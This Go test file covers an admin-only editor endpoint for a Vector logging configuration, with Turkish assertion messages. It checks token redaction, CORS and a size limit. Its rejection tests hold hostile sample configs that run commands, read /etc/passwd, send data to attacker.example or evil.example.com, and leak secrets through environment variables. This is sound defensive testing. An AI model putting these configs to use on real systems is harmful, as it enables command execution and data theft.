// SPDX-License-Identifier: BUSL-1.1
// Copyright (c) FK Labs LLC. Licensed under the Business Source License 1.1; see LICENSE in the repository root.

package api

import (
	"github.com/qubesight/control-plane/internal/vectorcheck"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"

	"github.com/qubesight/control-plane/internal/auth"
)

// Raw Vector configuration editor: writing is open only to the administrator and the content is validated. Since a Vector configuration can run commands in the container through components such as exec/file/lua/secret
// (writing the configuration turns into running commands) only the component types the product's pipeline depends on are allowed.

func vectorConfigRequest(h *VectorConfigHandler, role auth.Role, body string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(http.MethodPost, "/api/v1/system/vector-config", strings.NewReader(body))
	if role != "" {
		req = req.WithContext(auth.ContextWithUser(req.Context(), &auth.User{Username: "u", Role: role}))
	}
	rec := httptest.NewRecorder()
	h.Handle(rec, req)
	return rec
}

func newVectorConfigTestHandler(t *testing.T) (*VectorConfigHandler, string, *int) {
	t.Helper()
	file := filepath.Join(t.TempDir(), "vector.yaml")
	if err := os.WriteFile(file, []byte("sources: {}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	restarts := 0
	return &VectorConfigHandler{ConfigFile: file, Restart: func() { restarts++ }}, file, &restarts
}

func jsonConfigBody(cfg string) string {
	b := strings.Builder{}
	b.WriteString(`{"config":"`)
	for _, r := range cfg {
		switch r {
		case '\n':
			b.WriteString(`\n`)
		case '"':
			b.WriteString(`\"`)
		case '\\':
			b.WriteString(`\\`)
		default:
			b.WriteRune(r)
		}
	}
	b.WriteString(`"}`)
	return b.String()
}

func TestVectorConfigEndpointIsAdminOnlyAndAcceptsTheProductsOwnConfig(t *testing.T) {
	h, file, restarts := newVectorConfigTestHandler(t)
	own, err := renderVectorConfig(nil)
	if err != nil {
		t.Fatal(err)
	}
	if err := validateVectorConfig(string(own)); err != nil {
		t.Fatalf("ürünün kendi (şablondan üretilen) yapılandırması reddediliyor: %v", err)
	}
	body := jsonConfigBody(string(own))

	for _, role := range []auth.Role{auth.RoleAnalyst, auth.RoleDBA, auth.RoleAuditor, auth.RoleAccessManager} {
		if rec := vectorConfigRequest(h, role, body); rec.Code != http.StatusForbidden {
			t.Errorf("%s rolü ham yapılandırma yazabilmemeli: %d", role, rec.Code)
		}
	}
	if rec := vectorConfigRequest(h, "", body); rec.Code != http.StatusUnauthorized {
		t.Errorf("kimliksiz istek reddedilmeli: %d", rec.Code)
	}
	if got, _ := os.ReadFile(file); string(got) != "sources: {}\n" || *restarts != 0 {
		t.Fatalf("yetkisiz istekler dosyaya dokunmamalı, Vector'ü yeniden başlatmamalı (yeniden başlatma: %d)", *restarts)
	}

	if rec := vectorConfigRequest(h, auth.RoleAdmin, body); rec.Code != http.StatusOK {
		t.Fatalf("yönetici ürünün kendi yapılandırmasını yazabilmeli: %d %s", rec.Code, rec.Body.String())
	}
	if got, _ := os.ReadFile(file); string(got) != string(own) || *restarts != 1 {
		t.Fatalf("yapılandırma yazılmalı ve Vector bir kez yeniden başlatılmalı (yeniden başlatma: %d)", *restarts)
	}
	if leftovers, _ := filepath.Glob(filepath.Join(filepath.Dir(file), ".vector-*.tmp")); len(leftovers) != 0 {
		t.Errorf("geçici dosya kalmamalı: %v", leftovers)
	}
}

// SEC-02 #19: reading the raw Vector configuration is open to every role; the internal forwarding token embedded in it (QSINT, bypasses the allow list)
// is hidden in the response. If the hidden configuration is saved back as it is, the real token in the file is put back (internal forwarding is not broken).
func TestVectorConfigGetRedactsInternalTokenAndRoundTrips(t *testing.T) {
	h, file, _ := newVectorConfigTestHandler(t)
	token := strings.Repeat("ab12", 16)
	own, err := renderVectorConfigWith(nil, ingestGate{Enforce: true, CIDRs: []string{"10.0.0.0/8"}, Token: token, Marker: "m"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(string(own), token) {
		t.Fatal("test ön koşulu: belirteç yapılandırmada olmalı")
	}
	if err := os.WriteFile(file, own, 0o644); err != nil {
		t.Fatal(err)
	}
	for _, role := range []auth.Role{auth.RoleAuditor, auth.RoleAnalyst, auth.RoleDBA, auth.RoleAdmin} {
		req := httptest.NewRequest(http.MethodGet, "/api/v1/system/vector-config", nil)
		req = req.WithContext(auth.ContextWithUser(req.Context(), &auth.User{Username: "u", Role: role}))
		rec := httptest.NewRecorder()
		h.Handle(rec, req)
		if rec.Code != http.StatusOK || strings.Contains(rec.Body.String(), token) || !strings.Contains(rec.Body.String(), vectorTokenRedacted) {
			t.Fatalf("%s: GET belirteci gizlemeli: %d", role, rec.Code)
		}
	}
	// The administrator saves back the hidden configuration (what the editor showed): the real token is written to the file.
	if rec := vectorConfigRequest(h, auth.RoleAdmin, jsonConfigBody(redactVectorConfig(string(own)))); rec.Code != http.StatusOK {
		t.Fatalf("gizlenmiş yapılandırma kaydı: %d %s", rec.Code, rec.Body.String())
	}
	if got, _ := os.ReadFile(file); string(got) != string(own) {
		t.Fatal("geri kaydedilen yapılandırmada gerçek belirteç yerine konmalı")
	}
	// If there is no token in the file the placeholder is not written.
	if err := os.WriteFile(file, []byte("sources: {}\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if rec := vectorConfigRequest(h, auth.RoleAdmin, jsonConfigBody(redactVectorConfig(string(own)))); rec.Code != http.StatusBadRequest {
		t.Fatalf("belirteç geri konamıyorsa kayıt reddedilmeli: %d", rec.Code)
	}
	// The placeholder is not 64 hexadecimal characters: the QSINT parsing in VRL can never match it.
	if regexp.MustCompile(`^[0-9a-f]{64}$`).MatchString(vectorTokenRedacted) {
		t.Fatal("yer tutucu geçerli bir belirteç biçiminde olmamalı")
	}
}

func TestVectorConfigEndpointRefusesComponentsThatCanRunCommandsOrReachOut(t *testing.T) {
	h, file, restarts := newVectorConfigTestHandler(t)
	bad := map[string]string{
		"exec kaynağı":           "sources:\n  evil:\n    type: exec\n    mode: scheduled\n    command: [\"id\"]\nsinks:\n  out:\n    type: blackhole\n    inputs: [evil]\n",
		"file kaynağı":           "sources:\n  f:\n    type: file\n    include: [\"/etc/passwd\"]\nsinks:\n  out:\n    type: blackhole\n    inputs: [f]\n",
		"lua dönüşümü":           "sources:\n  s:\n    type: socket\n    mode: tcp\n    address: 0.0.0.0:1\ntransforms:\n  l:\n    type: lua\n    inputs: [s]\n    version: \"2\"\n    hooks:\n      process: \"function(e, emit) emit(e) end\"\nsinks:\n  out:\n    type: blackhole\n    inputs: [l]\n",
		"http çıkışı":            "sources:\n  s:\n    type: socket\n    mode: tcp\n    address: 0.0.0.0:1\nsinks:\n  out:\n    type: http\n    inputs: [s]\n    uri: https://attacker.example/x\n    encoding:\n      codec: json\n",
		"secret arka ucu":        "secret:\n  s:\n    type: exec\n    command: [\"id\"]\nsources:\n  s2:\n    type: socket\n    mode: tcp\n    address: 0.0.0.0:1\n",
		"bilinmeyen üst anahtar": "enrichment_tables:\n  t:\n    type: file\n    file:\n      path: /etc/passwd\n    encoding:\n      type: csv\n",
		"geçersiz YAML":          "sources: [unclosed",
		"boş":                    "",
		"bileşen nesne değil":    "sources:\n  s: 5\n",
		// The metrics exporter cannot read log events (only an internal_metrics source).
		"olaylar prometheus_exporter'a": "sources:\n  s:\n    type: socket\n    mode: tcp\n    address: 0.0.0.0:1\nsinks:\n  m:\n    type: prometheus_exporter\n    inputs: [s]\n    address: 0.0.0.0:9598\n",
		// The metric tagging transform (qs_metrics_tag) is accepted only if it reads internal_metrics only; if it also read a log source, events would be exposed over HTTP.
		"log + ölçüm remap'i prometheus_exporter'a": "sources:\n  s:\n    type: socket\n    mode: tcp\n    address: 0.0.0.0:1\n  im:\n    type: internal_metrics\ntransforms:\n  t:\n    type: remap\n    inputs: [im, s]\n    source: '.x = 1'\nsinks:\n  m:\n    type: prometheus_exporter\n    inputs: [t]\n    address: 0.0.0.0:9598\n",
		"zincirli remap prometheus_exporter'a":      "sources:\n  s:\n    type: socket\n    mode: tcp\n    address: 0.0.0.0:1\n  im:\n    type: internal_metrics\ntransforms:\n  t0:\n    type: remap\n    inputs: [s]\n    source: '.x = 1'\n  t:\n    type: remap\n    inputs: [t0]\n    source: '.x = 1'\nsinks:\n  m:\n    type: prometheus_exporter\n    inputs: [t]\n    address: 0.0.0.0:9598\n",
	}
	for name, cfg := range bad {
		rec := vectorConfigRequest(h, auth.RoleAdmin, jsonConfigBody(cfg))
		if rec.Code != http.StatusBadRequest {
			t.Errorf("%s: reddedilmeliydi, %d döndü", name, rec.Code)
		}
	}
	if got, _ := os.ReadFile(file); string(got) != "sources: {}\n" || *restarts != 0 {
		t.Fatalf("reddedilen istekler dosyaya dokunmamalı, Vector'ü yeniden başlatmamalı (yeniden başlatma: %d)", *restarts)
	}
}

func TestVectorConfigEndpointHasNoWildcardCORSAndLimitsTheBody(t *testing.T) {
	h, _, _ := newVectorConfigTestHandler(t)
	get := httptest.NewRequest(http.MethodGet, "/api/v1/system/vector-config", nil)
	rec := httptest.NewRecorder()
	h.Handle(rec, get)
	if rec.Code != http.StatusOK || rec.Header().Get("Access-Control-Allow-Origin") != "" {
		t.Errorf("GET: %d, CORS başlığı %q (boş olmalı)", rec.Code, rec.Header().Get("Access-Control-Allow-Origin"))
	}
	opt := httptest.NewRequest(http.MethodOptions, "/api/v1/system/vector-config", nil)
	rec = httptest.NewRecorder()
	h.Handle(rec, opt)
	if rec.Header().Get("Access-Control-Allow-Origin") != "" {
		t.Errorf("OPTIONS: CORS başlığı konmamalı: %q", rec.Header().Get("Access-Control-Allow-Origin"))
	}
	huge := `{"config":"` + strings.Repeat("a", vectorConfigMaxBytes+10) + `"}`
	if rec := vectorConfigRequest(h, auth.RoleAdmin, huge); rec.Code != http.StatusBadRequest {
		t.Errorf("gövde sınırı aşılınca reddedilmeli: %d", rec.Code)
	}
}

// The configuration the control plane generates (qs_metrics_tag -> qs_metrics_out) must pass the raw configuration endpoint's validation: the administrator
// must be able to read the file and save it back unchanged.
func TestRenderedVectorConfigPassesTheEndpointValidation(t *testing.T) {
	got, err := renderVectorConfig(nil)
	if err != nil {
		t.Fatal(err)
	}
	if err := validateVectorConfig(string(got)); err != nil {
		t.Fatalf("üretilen yapılandırma reddedildi: %v", err)
	}
	if !strings.Contains(string(got), "inputs: [\"qs_metrics_tag\"]") || !strings.Contains(string(got), vectorcheck.Placeholder) {
		t.Fatal("ölçüm çıkışı özet etiketli dönüşümü okumalı; şablon yer tutucuyu taşımalı (yazarken damgalanır)")
	}
}

// SEC-05 #11: environment variable substitution and the Kafka target.
func TestVectorConfigRejectsEnvInterpolationTricksAndForeignKafka(t *testing.T) {
	base := func(extra string) string {
		return "sources:\n  in:\n    type: syslog\n    mode: udp\n    address: 0.0.0.0:514\n" + extra
	}
	sink := func(bs string) string {
		return "sinks:\n  out:\n    type: kafka\n    inputs: [in]\n    bootstrap_servers: \"" + bs + "\"\n    topic: raw-db-logs\n    encoding:\n      codec: json\n"
	}
	bad := map[string]string{
		"anahtarda yer değiştirme":     base("transforms:\n  t:\n    \"ty${NOPE:-}pe\": exec\n    inputs: [in]\n    type: remap\n    source: '.a = 1'\n"),
		"izinsiz değişken (sır)":       base("transforms:\n  t:\n    type: remap\n    inputs: [in]\n    source: '.x = \"${GUARDIUM_SECRET_KEY}\"'\n"),
		"çıplak $AD":                   base("transforms:\n  t:\n    type: remap\n    inputs: [in]\n    source: '.x = \"$INTERNAL_API_TOKEN\"'\n"),
		"izinli değişken yanlış yerde": base("transforms:\n  t:\n    type: remap\n    inputs: [in]\n    source: '.x = \"${QS_KAFKA_SASL_PASSWORD:-}\"'\n"),
		"yorumda izinsiz değişken":     base("# ${GUARDIUM_SECRET_KEY}\n"),
		":? biçimi":                    base(sink("${QS_KAFKA_BOOTSTRAP:?yok}")),
		"öntanımda tırnak":             base(sink("${QS_KAFKA_BOOTSTRAP:-a\\\"b}")),
		"dış Kafka":                    base(sink("evil.example.com:9092")),
		"dış Kafka öntanımla":          base(sink("evil.example.com:9092,${QS_KAFKA_BOOTSTRAP}")),
	}
	for name, cfg := range bad {
		if err := validateVectorConfig(cfg); err == nil {
			t.Errorf("%s: kabul edilmemeliydi:\n%s", name, cfg)
		}
	}
	good := []string{
		base(sink("${QS_KAFKA_BOOTSTRAP:-redpanda:29092}")),
		base(sink("redpanda:29092")),
		base(sink("${QS_KAFKA_BOOTSTRAP}") + "    sasl:\n      enabled: ${QS_KAFKA_SASL_ENABLED:-false}\n      password: \"${QS_KAFKA_SASL_PASSWORD:-}\"\n"),
		base("transforms:\n  t:\n    type: remap\n    inputs: [in]\n    source: '.x = \"$$literal\"'\n"),
	}
	for i, cfg := range good {
		if err := validateVectorConfig(cfg); err != nil {
			t.Errorf("geçerli yapılandırma %d reddedildi: %v\n%s", i, err, cfg)
		}
	}
}
